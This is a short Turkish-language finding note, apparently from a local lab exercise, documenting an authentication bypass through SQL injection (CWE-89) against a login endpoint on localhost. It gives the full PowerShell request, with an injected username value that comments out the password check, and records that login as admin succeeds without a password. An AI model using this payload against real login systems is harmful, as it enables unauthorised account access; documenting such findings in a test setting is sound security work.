# Saldiri: Kimlik dogrulama atlatma
Zafiyet: V2 | OWASP: A03 | CWE: CWE-89

Komut:
Invoke-RestMethod -Method Post "http://127.0.0.1:8000/login?username=admin''--&password=x"

Sonuc: "ok": true donuyor, parola kontrolu atlatiliyor.
Etki: Herhangi bir kullaniciya (admin dahil) parola bilmeden giris yapilabiliyor.
